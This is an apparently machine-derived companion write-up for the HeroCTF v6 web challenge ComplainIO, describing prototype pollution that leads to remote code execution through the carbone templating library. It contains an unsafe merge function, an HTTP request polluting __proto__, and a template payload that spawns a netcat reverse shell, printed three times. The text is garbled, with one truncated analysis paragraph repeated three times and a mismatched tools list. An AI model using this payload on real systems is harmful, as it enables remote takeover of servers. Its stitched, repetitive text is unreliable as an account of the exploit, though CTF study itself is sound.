# ComplainIO

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EFAA0DD1B2F75970`
> Repository: HeroCTF/HeroCTF_v6
> Original path: Web/ComplainIO/README.md
> Source: https://github.com/HeroCTF/HeroCTF_v6/blob/2908eb81a8677da569a6a6b0007de8afcda3de20/Web/ComplainIO/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `prototype_pollution`
**Platform:** HeroCTF V 6
**Difficulty:** 

## Description

As a French person, we love to complain, so I've created a platform to automatically create complaint templates - we can't stop progress! Deploy on deploy.heroctf.fr Format : <REDACTED_FLAG> Author : Worty

## Concept

As a French person, we love to complain, so I've created a platform to automatically create complaint templates - we can't stop progress! Deploy on deploy.heroctf.fr Format : <REDACTED_FLAG> Author : Worty

## Objective

Reproduce the documented solution for ComplainIO and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write Up
- Write Up (command 2)
- Write Up (command 3)

## Tools

netcat, file, john

## Phases

### analysis: Write Up

This challenge involves a global prototype pollution to gain remote code execution inside the carbone library. (https://github.com/carboneio/carbone/commit/04f9feb24bfca23567706392f9ad2c53bbe4134e) The prototype pollution can be triggered when a POST request is made to /api/create_template due to this function : Example of a request to pollute a random attribute (not related to the challenge) : I will not demonstrate the analysis I made in the carbone library, but this library is really well don

```js
const FORBIDDEN_MODIFIED = ["id","username","password"];
const all_fields = FORBIDDEN_MODIFIED.concat(["firstname","lastname"]);

const merge = (obj1, obj2) => {
    for (let key of Object.keys(obj2)) {
      const val = obj2[key];
      if(FORBIDDEN_MODIFIED.includes(key)) {
        continue
      }
      if (typeof obj1[key] !== "undefined" && typeof val === "object") {
        obj1[key] = merge(obj1[key], val);
      } else {
        obj1[key] = val;
      }
    }
  
    return obj1;
};
```

**Expected:** {d.age:add(2)}
...
{d:__proto__;x=Object;w=a=x.constructor.call``;w.type="pipe";w.readable=1;w.writable=1;a.file="/bin/sh";a.args=["/bin/sh","-c","rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc 127.0.0.1 4444 >/tmp/f"];a.stdio=[w,w];ff=Function`process.binding\\x28\\x22spawn_sync\\x22\\x29.spawn\\x28a\\x29.output`;ff.call``//()}

### analysis: Write Up (command 2)

This challenge involves a global prototype pollution to gain remote code execution inside the carbone library. (https://github.com/carboneio/carbone/commit/04f9feb24bfca23567706392f9ad2c53bbe4134e) The prototype pollution can be triggered when a POST request is made to /api/create_template due to this function : Example of a request to pollute a random attribute (not related to the challenge) : I will not demonstrate the analysis I made in the carbone library, but this library is really well don

Documented artifact:
POST /api/create_template HTTP/1.1
Host: localhost:3000
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/114.0
Accept: application/json, text/javascript, */*; q=0.01
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Content-Type: application/json
Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6InRlc3QiLCJpYXQiOjE3MjQzNTcyNzd9.0PLLAhb3OEZmqpIi6cAYNa-jN1UXRWK785t3qXh5LQc
X-Requested-With: XMLHttpRequest
Content-Length: 175
Origin: http://localhost:3000
Connection: keep-alive
Referer: http://localhost:3000/complain
Cookie: flarum_remember=JlDQQq89nrmSLiddUNWFhKS62QhHXHa67huQlSE5; spip_admin=%40admin%40localhost
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin

{
  "firstname":"John",
  "lastname":"",
  "uuid":"1e200be4-009a-4726-9b2b-409e56578746",
  "id":1,
  "__proto__":{
    "polluted":1
  }
}

**Expected:** {d.age:add(2)}
...
{d:__proto__;x=Object;w=a=x.constructor.call``;w.type="pipe";w.readable=1;w.writable=1;a.file="/bin/sh";a.args=["/bin/sh","-c","rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc 127.0.0.1 4444 >/tmp/f"];a.stdio=[w,w];ff=Function`process.binding\\x28\\x22spawn_sync\\x22\\x29.spawn\\x28a\\x29.output`;ff.call``//()}

### analysis: Write Up (command 3)

This challenge involves a global prototype pollution to gain remote code execution inside the carbone library. (https://github.com/carboneio/carbone/commit/04f9feb24bfca23567706392f9ad2c53bbe4134e) The prototype pollution can be triggered when a POST request is made to /api/create_template due to this function : Example of a request to pollute a random attribute (not related to the challenge) : I will not demonstrate the analysis I made in the carbone library, but this library is really well don

```js
// lib/builder.js
if (existingFormatters[_functionStr] === undefined) {
  var _alternativeFnName = helper.findClosest(_functionStr, existingFormatters);
  throw Error('Formatter "'+_functionStr+'" does not exist. Do you mean "'+_alternativeFnName+'"?');
}
if ( (existingFormatters[_functionStr].canInjectXML === true && onlyFormatterWhichInjectXML === true)
  || (existingFormatters[_functionStr].canInjectXML !== true && onlyFormatterWhichInjectXML !== true)) {
  _lineOfCodes.push(varName +' = formatters.' + _functionStr + '.call(' + contextName + ', ' + varName + _argumentStr + ');\n');
}
```

**Expected:** {d.age:add(2)}
...
{d:__proto__;x=Object;w=a=x.constructor.call``;w.type="pipe";w.readable=1;w.writable=1;a.file="/bin/sh";a.args=["/bin/sh","-c","rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc 127.0.0.1 4444 >/tmp/f"];a.stdio=[w,w];ff=Function`process.binding\\x28\\x22spawn_sync\\x22\\x29.spawn\\x28a\\x29.output`;ff.call``//()}

## Source

- Repository: `HeroCTF/HeroCTF_v6`
- Path: `Web/ComplainIO/README.md`
- Commit: `2908eb81a8677da569a6a6b0007de8afcda3de20`
- URL: https://github.com/HeroCTF/HeroCTF_v6/blob/2908eb81a8677da569a6a6b0007de8afcda3de20/Web/ComplainIO/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
